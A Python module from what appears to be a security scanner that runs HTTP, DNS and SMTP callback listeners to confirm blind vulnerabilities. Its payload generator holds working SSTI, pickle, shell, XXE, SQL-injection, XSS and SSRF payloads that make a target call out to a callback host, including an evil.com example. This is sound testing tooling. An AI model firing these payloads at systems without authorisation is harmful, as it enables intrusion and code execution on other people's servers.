"""OOB (Out-of-Band) Detection Infrastructure."""

from __future__ import annotations

import base64
import hashlib
import json
import random
import re
import secrets
import socket
import socketserver
import string
import struct
import threading
import time
from dataclasses import dataclass, field
from datetime import UTC, datetime
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path
from typing import Any
from urllib.parse import parse_qs, urlparse

from scanner.core.db import Database


def _now() -> str:
    return datetime.now(UTC).isoformat()


def _random_id(length: int = 12) -> str:
    alphabet = string.ascii_lowercase + string.digits
    return "".join(secrets.choice(alphabet) for _ in range(length))


def _generate_token() -> str:
    return secrets.token_urlsafe(16)


@dataclass
class OOBInteraction:
    """A single OOB interaction/callback."""
    id: str
    interaction_type: str  # http, dns, ftp, smtp, etc.
    timestamp: str
    source_ip: str
    headers: dict[str, str]
    query_params: dict[str, list[str]]
    body: str
    payload_id: str | None = None
    raw_request: str = ""


@dataclass
class InjectedPayload:
    """A payload that was injected during testing."""
    id: str
    payload_type: str  # ssti, xss, ssrf, xxe, rce, etc.
    target_url: str
    parameter: str
    payload: str
    expected_callback: str
    injected_at: str
    context: dict = field(default_factory=dict)


class DNSListener:
    """Minimal UDP DNS server answering A queries for callbacks.

    The first subdomain label is treated as the payload id
    (``<payload_id>.<domain>``), which is how blind DNS exfiltration works
    when the target has no HTTP egress.
    """

    def __init__(self, host: str = "0.0.0.0", port: int = 5353,
                 on_interaction=None):
        self.host = host
        self.port = port
        self.on_interaction = on_interaction
        self.interactions: list[OOBInteraction] = []
        self._sock: socket.socket | None = None
        self._thread: threading.Thread | None = None
        self._running = False

    def start(self):
        self._sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self._sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._sock.bind((self.host, self.port))
        self.port = self._sock.getsockname()[1]
        self._running = True
        self._thread = threading.Thread(target=self._loop, daemon=True)
        self._thread.start()

    def stop(self):
        self._running = False
        if self._sock:
            try:
                self._sock.close()
            except OSError:
                pass
        if self._thread:
            self._thread.join(timeout=3)

    def _loop(self):
        while self._running and self._sock:
            try:
                data, addr = self._sock.recvfrom(4096)
            except OSError:
                break
            try:
                response, interaction = self._handle(data, addr)
            except Exception:
                continue
            if interaction is not None:
                self.interactions.append(interaction)
                if self.on_interaction:
                    self.on_interaction(interaction)
            if response:
                try:
                    self._sock.sendto(response, addr)
                except OSError:
                    pass

    @staticmethod
    def _parse_question(data: bytes):
        tid, _flags, qdcount = struct.unpack(">HHH", data[:6])
        offset = 12
        labels: list[str] = []
        while offset < len(data):
            length = data[offset]
            if length == 0:
                offset += 1
                break
            offset += 1
            labels.append(data[offset:offset + length].decode("utf-8", "replace"))
            offset += length
        qtype, qclass = struct.unpack(">HH", data[offset:offset + 4]) if offset + 4 <= len(data) else (1, 1)
        question = data[12:offset + 4]
        return tid, labels, qtype, qclass, question

    def _handle(self, data: bytes, addr):
        if len(data) < 13:
            return None, None
        tid, labels, qtype, _qclass, question = self._parse_question(data)
        qname = ".".join(labels)
        payload_id = labels[0].lower() if labels else None
        interaction = OOBInteraction(
            id=_generate_token(), interaction_type="dns", timestamp=_now(),
            source_ip=addr[0], headers={"qname": qname, "qtype": str(qtype)},
            query_params={}, body=qname, payload_id=payload_id,
            raw_request=f"DNS query {qname} type={qtype} from {addr[0]}")
        # Response: NOERROR, QD=1, AN=1 for A queries (127.0.0.1 answer).
        ancount = 1 if qtype == 1 else 0
        header = struct.pack(">HHHHHH", tid, 0x8180, 1, ancount, 0, 0)
        response = header + question
        if ancount:
            response += struct.pack(">HHHIH", 0xC00C, 1, 1, 60, 4) + bytes([127, 0, 0, 1])
        return response, interaction


class SMTPListener:
    """Minimal SMTP receiver capturing envelope + DATA for callbacks."""

    def __init__(self, host: str = "0.0.0.0", port: int = 2525,
                 on_interaction=None):
        self.host = host
        self.port = port
        self.on_interaction = on_interaction
        self.interactions: list[OOBInteraction] = []
        self._server: socketserver.ThreadingTCPServer | None = None
        self._thread: threading.Thread | None = None

    def start(self):
        listener = self

        class Handler(socketserver.StreamRequestHandler):
            def handle(self):
                self.wfile.write(b"220 enumerator-oob ESMTP ready\r\n")
                mail_from = ""
                rcpts: list[str] = []
                data_lines: list[str] = []
                in_data = False
                while True:
                    raw = self.rfile.readline(65536)
                    if not raw:
                        break
                    line = raw.decode("utf-8", "replace").rstrip("\r\n")
                    if in_data:
                        if line == ".":
                            in_data = False
                            self._record(mail_from, rcpts, data_lines)
                            data_lines = []
                            rcpts = []
                            self.wfile.write(b"250 OK queued\r\n")
                        else:
                            data_lines.append(line)
                        continue
                    upper = line.upper()
                    if upper.startswith(("HELO", "EHLO")):
                        self.wfile.write(b"250 enumerator-oob\r\n")
                    elif upper.startswith("MAIL FROM:"):
                        mail_from = line[10:].strip()
                        self.wfile.write(b"250 OK\r\n")
                    elif upper.startswith("RCPT TO:"):
                        rcpts.append(line[8:].strip())
                        self.wfile.write(b"250 OK\r\n")
                    elif upper == "DATA":
                        in_data = True
                        self.wfile.write(b"354 End data with <CR><LF>.<CR><LF>\r\n")
                    elif upper == "QUIT":
                        self.wfile.write(b"221 Bye\r\n")
                        break
                    elif upper in ("RSET", "NOOP"):
                        self.wfile.write(b"250 OK\r\n")
                    else:
                        self.wfile.write(b"250 OK\r\n")

            def _record(self, mail_from, rcpts, data_lines):
                body = "\n".join(data_lines)
                payload_id = None
                for rcpt in rcpts:
                    local = rcpt.strip("<>").split("@")[0]
                    token = local.split(".")[0].strip().lower()
                    if re.fullmatch(r"[a-z0-9][a-z0-9_\-]{5,}", token):
                        payload_id = token
                        break
                if not payload_id:
                    m = re.search(r"(?i)(?:id|token|callback)[=: ]+([a-z0-9_\-]{6,})", body)
                    if m:
                        payload_id = m.group(1).lower()
                interaction = OOBInteraction(
                    id=_generate_token(), interaction_type="smtp",
                    timestamp=_now(), source_ip=self.client_address[0],
                    headers={"mail_from": mail_from, "rcpt_to": ";".join(rcpts)},
                    query_params={}, body=body[:20000],
                    payload_id=payload_id,
                    raw_request=f"MAIL FROM:{mail_from} RCPT:{rcpts}\n{body[:4000]}")
                listener.interactions.append(interaction)
                if listener.on_interaction:
                    listener.on_interaction(interaction)

        self._server = socketserver.ThreadingTCPServer(
            (self.host, self.port), Handler)
        self._server.daemon_threads = True
        self._server.allow_reuse_address = True
        self.port = self._server.server_address[1]
        self._thread = threading.Thread(
            target=self._server.serve_forever, daemon=True)
        self._thread.start()

    def stop(self):
        if self._server:
            self._server.shutdown()
            self._server.server_close()


class OOBServer:
    """HTTP server for receiving OOB callbacks."""

    def __init__(self, host: str = "0.0.0.0", port: int = 8080, db: Database | None = None,
                 dns_port: int | None = None, smtp_port: int | None = None):
        self.host = host
        self.port = port
        self.db = db
        self.dns_port = dns_port
        self.smtp_port = smtp_port
        self.dns_listener: DNSListener | None = None
        self.smtp_listener: SMTPListener | None = None
        self.interactions: list[OOBInteraction] = []
        self._lock = threading.Lock()
        self._server: HTTPServer | None = None
        self._thread: threading.Thread | None = None
        self._running = False

    def _record(self, interaction: OOBInteraction) -> None:
        with self._lock:
            self.interactions.append(interaction)
        if self.db:
            try:
                self._store_interaction(interaction)
            except Exception:
                pass  # storage is best-effort; in-memory record stands

    def _make_handler(self):
        """Create request handler with access to this server instance."""
        server = self

        class CallbackHandler(BaseHTTPRequestHandler):
            def log_message(self, format, *args):
                pass  # Suppress default logging

            def do_GET(self):
                self._handle_request("GET")

            def do_POST(self):
                self._handle_request("POST")

            def do_PUT(self):
                self._handle_request("PUT")

            def do_DELETE(self):
                self._handle_request("DELETE")

            def do_HEAD(self):
                self._handle_request("HEAD")

            def _handle_request(self, method: str):
                # Parse request
                parsed = urlparse(self.path)
                query_params = parse_qs(parsed.query)

                # Read body
                content_length = int(self.headers.get("Content-Length", 0))
                body = ""
                if content_length > 0:
                    body = self.rfile.read(content_length).decode("utf-8", errors="replace")

                # Extract payload ID from query or body
                payload_id = None
                for key in ["id", "token", "callback_id", "cid"]:
                    if key in query_params:
                        payload_id = query_params[key][0]
                        break

                if not payload_id and body:
                    try:
                        data = json.loads(body)
                        for key in ["id", "token", "callback_id", "cid"]:
                            if key in data:
                                payload_id = data[key]
                                break
                    except json.JSONDecodeError:
                        pass

                if not payload_id:
                    # Path-token style callbacks: /<payload_id>/...
                    segments = [s for s in parsed.path.split("/") if s]
                    if segments and re.fullmatch(r"[a-z0-9][a-z0-9_\-]{5,}",
                                                  segments[0].lower()):
                        payload_id = segments[0].lower()

                # Create interaction
                interaction = OOBInteraction(
                    id=_generate_token(),
                    interaction_type="http",
                    timestamp=_now(),
                    source_ip=self.client_address[0],
                    headers=dict(self.headers),
                    query_params=query_params,
                    body=body,
                    payload_id=payload_id,
                    raw_request=f"{method} {self.path} HTTP/1.1\n" + "\n".join(f"{k}: {v}" for k, v in self.headers.items()) + f"\n\n{body}",
                )

                # Store interaction
                server._record(interaction)

                # Respond
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(json.dumps({
                    "status": "ok",
                    "interaction_id": interaction.id,
                }).encode())

        return CallbackHandler

    def _store_interaction(self, interaction: OOBInteraction):
        """Store interaction in database."""
        with self.db.session() as s:
            from scanner.core.db import OOBCallback as CallbackModel
            row = CallbackModel(
                server_id=1,  # Would be actual server ID
                interaction_id=interaction.id,
                interaction_type=interaction.interaction_type,
                source_ip=interaction.source_ip,
                headers=json.dumps(interaction.headers),
                query_params=json.dumps(interaction.query_params),
                body=interaction.body,
                payload_id=interaction.payload_id,
                raw_request=interaction.raw_request,
                received_at=interaction.timestamp,
            )
            s.add(row)
            s.commit()

    def start(self):
        """Start the OOB server."""
        if self._running:
            return

        handler = self._make_handler()
        self._server = HTTPServer((self.host, self.port), handler)
        self.port = self._server.server_address[1]
        self._thread = threading.Thread(target=self._server.serve_forever, daemon=True)
        self._thread.start()
        self._running = True

        # Wait for server to start
        time.sleep(0.5)
        if self.dns_port is not None:
            self.dns_listener = DNSListener(self.host, self.dns_port,
                                            on_interaction=self._record)
            self.dns_listener.start()
            self.dns_port = self.dns_listener.port
        if self.smtp_port is not None:
            self.smtp_listener = SMTPListener(self.host, self.smtp_port,
                                              on_interaction=self._record)
            self.smtp_listener.start()
            self.smtp_port = self.smtp_listener.port

    def stop(self):
        """Stop the OOB server."""
        if self.dns_listener:
            self.dns_listener.stop()
            self.dns_listener = None
        if self.smtp_listener:
            self.smtp_listener.stop()
            self.smtp_listener = None
        if self._server:
            self._server.shutdown()
            self._server.server_close()
        if self._thread:
            self._thread.join(timeout=5)
        self._running = False

    def get_interactions(self, payload_id: str | None = None,
                         since: str | None = None) -> list[OOBInteraction]:
        """Get recorded interactions."""
        with self._lock:
            results = list(self.interactions)

        if payload_id:
            results = [i for i in results if i.payload_id == payload_id]
        if since:
            results = [i for i in results if i.timestamp >= since]

        return results

    def clear_interactions(self):
        """Clear recorded interactions."""
        with self._lock:
            self.interactions.clear()


class BlindPayloadGenerator:
    """Generate blind payloads with unique identifiers for OOB detection."""

    def __init__(self, callback_domain: str, callback_port: int | None = None):
        self.callback_domain = callback_domain
        self.callback_port = callback_port
        self.base_url = f"http://{callback_domain}"
        if callback_port and callback_port != 80:
            self.base_url += f":{callback_port}"

    def _make_callback_url(self, payload_id: str, path: str = "/") -> str:
        return f"{self.base_url}{path}?id={payload_id}"

    def dns_name(self, payload_id: str, label: str = "") -> str:
        """DNS callback hostname ``[label.]<payload_id>.<domain>`` for
        targets with DNS-only egress (blind SSRF/SQLi/XXE/RCE)."""
        parts = [p for p in (label, payload_id, self.callback_domain) if p]
        return ".".join(parts)

    def generate_dns_payloads(self, payload_id: str) -> list[dict]:
        dns = self.dns_name(payload_id)
        return [
            {"name": "nslookup", "payload": f"nslookup {dns}", "context": "shell"},
            {"name": "curl_dns_host", "payload": f"curl http://{dns}/", "context": "shell"},
            {"name": "mysql_load_file_dns",
             "payload": f"' UNION SELECT LOAD_FILE('\\\\{dns}\\share')--", "context": "sql"},
            {"name": "mssql_openrowset_dns",
             "payload": f"'; EXEC master..xp_dirtree '\\\\{dns}\\share';--", "context": "sql"},
            {"name": "xxe_dns_entity",
             "payload": f'<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://{dns}/x">]><foo>&xxe;</foo>',
             "context": "xml"},
        ]

    def generate_ssti_payloads(self, payload_id: str) -> list[dict]:
        """Generate SSTI payloads with OOB callbacks."""
        callback = self._make_callback_url(payload_id, "/ssti")
        return [
            {"name": "jinja2_basic", "payload": f"{{{{request.application.__globals__.__builtins__.__import__('os').popen('curl {callback}').read()}}}}", "context": "template"},
            {"name": "jinja2_config", "payload": f"{{{{config.__class__.__init__.__globals__['os'].popen('curl {callback}').read()}}}}", "context": "template"},
            {"name": "twig", "payload": "{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('curl " + callback + "')}}", "context": "template"},
            {"name": "freemarker", "payload": f"<#assign ex=\"freemarker.template.utility.Execute\"?new()>${{ex(\"curl {callback}\")}}", "context": "template"},
            {"name": "velocity", "payload": f"#set($x=$rt.getRuntime().exec('curl {callback}'))", "context": "template"},
        ]

    def generate_ssrf_payloads(self, payload_id: str) -> list[dict]:
        """Generate SSRF payloads with OOB callbacks."""
        callback = self._make_callback_url(payload_id, "/ssrf")
        return [
            {"name": "basic", "payload": callback, "context": "url"},
            {"name": "localhost_bypass", "payload": f"http://localhost@{callback}", "context": "url"},
            {"name": "ipv6_localhost", "payload": f"http://[::1]@{callback}", "context": "url"},
            {"name": "redirect", "payload": f"http://example.com@evil.com/{callback}", "context": "url"},
            {"name": "dns_rebinding", "payload": f"http://{payload_id}.{self.callback_domain}{callback}", "context": "url"},
        ]

    def generate_xxe_payloads(self, payload_id: str) -> list[dict]:
        """Generate XXE payloads with OOB callbacks."""
        callback = self._make_callback_url(payload_id, "/xxe")
        dtd_url = f"http://{self.callback_domain}/evil.dtd"
        return [
            {"name": "basic_oob", "payload": f"""<!DOCTYPE foo [<!ENTITY xxe SYSTEM "{callback}">]><foo>&xxe;</foo>""", "context": "xml"},
            {"name": "parameter_entity", "payload": f"""<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "{dtd_url}">%xxe;]><foo/ >""", "context": "xml"},
            {"name": "ftp_exfil", "payload": f"""<!DOCTYPE foo [<!ENTITY xxe SYSTEM "ftp://{self.callback_domain}/">]><foo>&xxe;</foo>""", "context": "xml"},
        ]

    def generate_rce_payloads(self, payload_id: str) -> list[dict]:
        """Generate RCE payloads with OOB callbacks."""
        callback = self._make_callback_url(payload_id, "/rce")
        return [
            {"name": "bash_curl", "payload": f"curl {callback}", "context": "shell"},
            {"name": "bash_wget", "payload": f"wget {callback}", "context": "shell"},
            {"name": "python_requests", "payload": f"python3 -c \"import requests; requests.get('{callback}')\"", "context": "shell"},
            {"name": "node_fetch", "payload": f"node -e \"require('http').get('{callback}')\"", "context": "shell"},
            {"name": "php_file_get", "payload": f"php -r \"file_get_contents('{callback}');\"", "context": "shell"},
            {"name": "perl_lwp", "payload": f"perl -MLWP::Simple -e \"get('{callback}')\"", "context": "shell"},
        ]

    def generate_xss_payloads(self, payload_id: str) -> list[dict]:
        """Generate XSS payloads with OOB callbacks."""
        callback = self._make_callback_url(payload_id, "/xss")
        return [
            {"name": "img_onerror", "payload": f"<img src=x onerror=fetch('{callback}')>", "context": "html"},
            {"name": "svg_onload", "payload": f"<svg onload=fetch('{callback}')>", "context": "html"},
            {"name": "script_fetch", "payload": f"<script>fetch('{callback}')</script>", "context": "html"},
            {"name": "dom_based", "payload": f"javascript:fetch('{callback}')", "context": "url"},
        ]

    def generate_sqli_payloads(self, payload_id: str) -> list[dict]:
        """Generate SQLi payloads with OOB callbacks (time-based/boolean)."""
        callback = self._make_callback_url(payload_id, "/sqli")
        return [
            {"name": "mssql_xp_dirtree", "payload": f"'; EXEC master..xp_dirtree '{callback}';--", "context": "sql"},
            {"name": "mysql_load_file", "payload": f"' UNION SELECT LOAD_FILE('{callback}')--", "context": "sql"},
            {"name": "postgres_dblink", "payload": f"'; SELECT dblink_connect('host={self.callback_domain} dbname=postgres');--", "context": "sql"},
            {"name": "oracle_utl_http", "payload": f"'; SELECT UTL_HTTP.REQUEST('{callback}') FROM DUAL;--", "context": "sql"},
        ]

    def generate_deserialization_payloads(self, payload_id: str) -> list[dict]:
        """Generate deserialization payloads with OOB callbacks (ysoserial-style)."""
        callback = self._make_callback_url(payload_id, "/deserial")
        return [
            {"name": "java_url_dns", "payload": base64.b64encode(f"java -jar ysoserial.jar URLDNS {callback}".encode()).decode(), "context": "java_serialized"},
            {"name": "php_phar", "payload": f"phar://{callback}/test", "context": "php_phar"},
            {"name": "python_pickle", "payload": f"cos\nsystem\n(S'curl {callback}'\ntR.", "context": "python_pickle"},
        ]

    def generate_all(self, payload_id: str | None = None) -> dict[str, list[dict]]:
        """Generate all payload types for a given ID."""
        if not payload_id:
            payload_id = _random_id()

        return {
            "ssti": self.generate_ssti_payloads(payload_id),
            "ssrf": self.generate_ssrf_payloads(payload_id),
            "xxe": self.generate_xxe_payloads(payload_id),
            "rce": self.generate_rce_payloads(payload_id),
            "xss": self.generate_xss_payloads(payload_id),
            "sqli": self.generate_sqli_payloads(payload_id),
            "deserialization": self.generate_deserialization_payloads(payload_id),
        }


class CorrelationEngine:
    """Correlate OOB interactions with injected payloads."""

    def __init__(self, db: Database | None = None):
        self.db = db
        self.injected_payloads: dict[str, InjectedPayload] = {}

    def register_payload(self, payload: InjectedPayload):
        """Register an injected payload for correlation."""
        self.injected_payloads[payload.id] = payload

    def register_payloads(self, payloads: list[InjectedPayload]):
        """Register multiple payloads."""
        for p in payloads:
            self.register_payload(p)

    def correlate(self, interactions: list[OOBInteraction]) -> list[dict]:
        """Correlate interactions with registered payloads."""
        results = []

        for interaction in interactions:
            if not interaction.payload_id:
                results.append({
                    "interaction": interaction,
                    "matched": False,
                    "reason": "no_payload_id",
                })
                continue

            payload = self.injected_payloads.get(interaction.payload_id)
            if not payload:
                results.append({
                    "interaction": interaction,
                    "matched": False,
                    "reason": "unknown_payload_id",
                })
                continue

            results.append({
                "interaction": interaction,
                "matched": True,
                "payload": payload,
                "correlation": {
                    "type": payload.payload_type,
                    "target": payload.target_url,
                    "parameter": payload.parameter,
                    "injected_at": payload.injected_at,
                    "received_at": interaction.timestamp,
                    "latency_seconds": self._calc_latency(payload.injected_at, interaction.timestamp),
                },
            })

        return results

    def _calc_latency(self, injected: str, received: str) -> float:
        """Calculate latency between injection and callback."""
        try:
            from dateutil import parser
            t1 = parser.isoparse(injected)
            t2 = parser.isoparse(received)
            return (t2 - t1).total_seconds()
        except Exception:
            return 0.0

    def get_unmatched_interactions(self, interactions: list[OOBInteraction]) -> list[OOBInteraction]:
        """Get interactions that didn't match any registered payload."""
        return [i for i in interactions if not i.payload_id or i.payload_id not in self.injected_payloads]

    def get_matched_payloads(self, interactions: list[OOBInteraction]) -> list[InjectedPayload]:
        """Get payloads that received callbacks."""
        payload_ids = {i.payload_id for i in interactions if i.payload_id}
        return [self.injected_payloads[pid] for pid in payload_ids if pid in self.injected_payloads]


class OOBManager:
    """High-level manager for OOB detection operations."""

    def __init__(self, db: Database, program_id: int,
                 callback_domain: str, callback_port: int | None = None):
        self.db = db
        self.program_id = program_id
        self.server = OOBServer(db=db)
        self.generator = BlindPayloadGenerator(callback_domain, callback_port)
        self.correlator = CorrelationEngine(db)

    def start_server(self, host: str = "0.0.0.0", port: int = 8080,
                     dns_port: int | None = None, smtp_port: int | None = None):
        """Start the OOB callback server (HTTP always; DNS/SMTP opt-in)."""
        self.server.host = host
        self.server.port = port
        self.server.dns_port = dns_port
        self.server.smtp_port = smtp_port
        self.server.start()

    def stop_server(self):
        """Stop the OOB callback server."""
        self.server.stop()

    def inject_payload(self, target_url: str, parameter: str,
                       payload_type: str, payload: str,
                       context: dict | None = None) -> InjectedPayload:
        """Record an injected payload."""
        payload_id = _random_id()
        injected = InjectedPayload(
            id=payload_id,
            payload_type=payload_type,
            target_url=target_url,
            parameter=parameter,
            payload=payload,
            expected_callback=self.generator._make_callback_url(payload_id),
            injected_at=_now(),
            context=context or {},
        )
        self.correlator.register_payload(injected)
        return injected

    def inject_payloads_for_target(self, target_url: str, parameter: str,
                                   payload_types: list[str] | None = None) -> list[InjectedPayload]:
        """Generate and inject multiple payloads for a target."""
        if not payload_types:
            payload_types = ["ssti", "ssrf", "xxe", "rce", "xss", "sqli", "deserialization"]

        all_payloads = self.generator.generate_all()
        injected = []

        for ptype in payload_types:
            if ptype not in all_payloads:
                continue
            for p in all_payloads[ptype]:
                injected.append(self.inject_payload(
                    target_url, parameter, ptype, p["payload"],
                    context={"name": p["name"], "original_context": p["context"]}
                ))

        return injected

    def check_callbacks(self, payload_id: str | None = None) -> list[dict]:
        """Check for callbacks and correlate."""
        interactions = self.server.get_interactions(payload_id)
        return self.correlator.correlate(interactions)

    def promote_matches(self) -> dict:
        """Create findings for matched payloads (blind vulns confirmed by a
        real callback). Idempotent per payload id within this manager."""
        promoted: list[dict] = []
        seen: set[str] = getattr(self, "_promoted_ids", set())
        for corr in self.check_callbacks():
            if not corr.get("matched"):
                continue
            payload: InjectedPayload = corr["payload"]
            if payload.id in seen:
                continue
            seen.add(payload.id)
            blob = json.dumps({"payload": payload.__dict__,
                               "interaction": corr["interaction"].__dict__},
                              default=str)
            evidence_id = self.db.create_evidence(
                self.program_id, "oob-callback",
                f"oob/{payload.id}.json",
                hashlib.sha256(blob.encode()).hexdigest(), len(blob),
                mime="application/json",
                metadata={"payload_id": payload.id, "type": payload.payload_type})
            fid = self.db.create_finding_from_candidate(self.program_id, {
                "title": f"Blind {payload.payload_type.upper()} at "
                         f"{payload.target_url} ({payload.parameter})",
                "class": f"blind_{payload.payload_type}",
                "severity": "high", "confidence": "high",
                "location": payload.target_url,
            }, evidence_id=str(evidence_id))
            promoted.append({"payload_id": payload.id, "finding_id": fid,
                             "type": payload.payload_type})
        self._promoted_ids = seen
        return {"promoted": promoted, "count": len(promoted)}

    def get_results(self) -> dict:
        """Get summary of OOB detection results."""
        interactions = self.server.get_interactions()
        correlations = self.correlator.correlate(interactions)

        matched = [c for c in correlations if c["matched"]]
        unmatched = [c for c in correlations if not c["matched"]]

        return {
            "total_interactions": len(interactions),
            "matched_callbacks": len(matched),
            "unmatched_callbacks": len(unmatched),
            "vulnerable_payloads": len(self.correlator.get_matched_payloads(interactions)),
            "details": correlations,
        }


def oob_doctor(host: str = "127.0.0.1") -> dict:
    """Loopback self-test: HTTP, DNS and SMTP listeners on ephemeral ports.

    Verifies bind/serve/capture for each channel and returns actionable
    hints. Never touches the public network.
    """
    checks: list[dict] = []
    server = OOBServer(host=host, port=0, db=None, dns_port=0, smtp_port=0)
    try:
        server.start()
        # HTTP self-test (query-token + path-token styles)
        for style, url in (
                ("http_query", f"http://{host}:{server.port}/cb?id=doctorhttp1"),
                ("http_path", f"http://{host}:{server.port}/doctorpath1/x")):
            try:
                with socket.create_connection((host, server.port), timeout=3) as s:
                    path = "/" + url.split("/", 3)[-1]
                    s.sendall(f"GET {path} HTTP/1.0\r\nHost: {host}\r\n\r\n".encode())
                    s.recv(4096)
                ok = any(i.payload_id in ("doctorhttp1", "doctorpath1")
                         for i in server.get_interactions())
                checks.append({"channel": style, "ok": ok,
                               "hint": "" if ok else "HTTP callback not recorded; check port/bind."})
            except OSError as exc:
                checks.append({"channel": style, "ok": False, "hint": str(exc)})
        # DNS self-test
        try:
            qname = "doctordns1.example.test"
            labels = b"".join(bytes([len(p)]) + p.encode() for p in qname.split(".")) + b"\x00"
            query = struct.pack(">HHHHHH", 0x1234, 0x0100, 1, 0, 0, 0) + labels + struct.pack(">HH", 1, 1)
            with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as udp:
                udp.settimeout(3)
                udp.sendto(query, (host, server.dns_port))
                udp.recvfrom(4096)
            ok = any(i.payload_id == "doctordns1" for i in server.get_interactions())
            checks.append({"channel": "dns", "ok": ok,
                           "hint": "" if ok else "DNS query not recorded; UDP may be blocked or port <1024 needs privileges."})
        except OSError as exc:
            checks.append({"channel": "dns", "ok": False, "hint": str(exc)})
        # SMTP self-test
        try:
            with socket.create_connection((host, server.smtp_port), timeout=3) as s:
                f = s.makefile("rb")
                f.readline()
                for cmd in (b"HELO doctor\r\n", b"MAIL FROM:<a@b.test>\r\n",
                            b"RCPT TO:<doctorsmtp1@oob.test>\r\n", b"DATA\r\n",
                            b"Subject: doctor\r\n\r\nbody\r\n.\r\n", b"QUIT\r\n"):
                    s.sendall(cmd)
                    if not cmd.startswith(b"Subject"):
                        f.readline()
            ok = any(i.payload_id == "doctorsmtp1" for i in server.get_interactions())
            checks.append({"channel": "smtp", "ok": ok,
                           "hint": "" if ok else "SMTP message not recorded; check port/bind."})
        except OSError as exc:
            checks.append({"channel": "smtp", "ok": False, "hint": str(exc)})
    finally:
        server.stop()
    return {"host": host, "ok": all(c["ok"] for c in checks), "checks": checks,
            "hint": "For real targets the callback host must be publicly "
                    "reachable (public IP/hostname), not loopback."}